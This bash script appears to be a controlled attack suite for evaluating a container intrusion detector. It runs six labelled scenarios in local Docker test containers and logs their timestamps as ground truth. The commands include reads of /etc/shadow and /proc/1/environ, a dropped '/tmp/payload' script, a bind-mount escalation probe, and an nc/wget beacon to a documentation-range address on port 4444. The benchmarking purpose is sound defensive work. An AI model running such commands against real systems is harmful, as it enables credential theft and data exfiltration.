#!/usr/bin/env bash
set -euo pipefail

# Controlled 6-Scenario Attack Suite (Phase 5 Evaluation)
# Runs inside the isolated local testbed containers and logs exact ground-truth
# timestamps to results/attack_ground_truth.jsonl for benchmark alignment.

GT_FILE="${1:-results/attack_ground_truth.jsonl}"
mkdir -p "$(dirname "$GT_FILE")"
: > "$GT_FILE"

log_gt() {
  local scenario="$1"
  local container="$2"
  local ts
  ts="$(date -u +"%Y-%m-%dT%H:%M:%SZ")"
  printf '{"timestamp":"%s","scenario":"%s","container":"%s"}\n' "$ts" "$scenario" "$container" >> "$GT_FILE"
  echo "[attack] $ts | $scenario -> $container"
}

echo "[attack] Executing 6 controlled attack scenarios against testbed containers..."

# 1. Interactive Shell Spawn (Baseline)
log_gt "scenario_1_interactive_shell" "target_nginx"
docker exec target_nginx /bin/sh -c "id && uname -a" >/dev/null 2>&1 || true
sleep 2

# 2. Living-off-the-Land (LotL) Reconnaissance via python3 inside Flask
log_gt "scenario_2_lotl_recon" "target_flask"
docker exec target_flask python3 -c "open('/etc/passwd').read(); import socket; s=socket.socket(); s.settimeout(1); s.connect_ex(('172.18.0.4', 80)); s.close()" >/dev/null 2>&1 || true
sleep 2

# 3. Dropped Binary Execution (/tmp/payload)
log_gt "scenario_3_dropped_binary" "target_flask"
docker exec target_flask python3 -c "import pathlib, os; p=pathlib.Path('/tmp/payload'); p.write_text('#!/bin/sh\necho pwned\n'); os.chmod(p, 0o755)" >/dev/null 2>&1 || true
docker exec target_flask /tmp/payload >/dev/null 2>&1 || true
sleep 2

# 4. Sensitive File / Credential Access (/etc/shadow & /proc/1/environ)
log_gt "scenario_4_sensitive_file" "target_nginx"
docker exec target_nginx /bin/sh -c "cat /etc/shadow >/dev/null 2>&1 || true; head -c 64 /proc/1/environ >/dev/null 2>&1 || true" >/dev/null 2>&1 || true
sleep 2

# 5. Anomalous Outbound Connection (C2 / Exfiltration from Postgres)
log_gt "scenario_5_c2_egress" "target_postgres"
docker exec target_postgres sh -c "nc -w 1 198.51.100.42 4444 >/dev/null 2>&1 || wget -q -T 1 http://198.51.100.42:4444/beacon -O /dev/null 2>&1 || true" >/dev/null 2>&1 || true
sleep 2

# 6. Privilege / Capability Escalation Attempt (mount probe)
log_gt "scenario_6_priv_esc" "target_nginx"
docker exec target_nginx /bin/mount -o bind / /mnt >/dev/null 2>&1 || true

echo "[attack] All 6 scenarios completed. Ground truth logged to $GT_FILE"
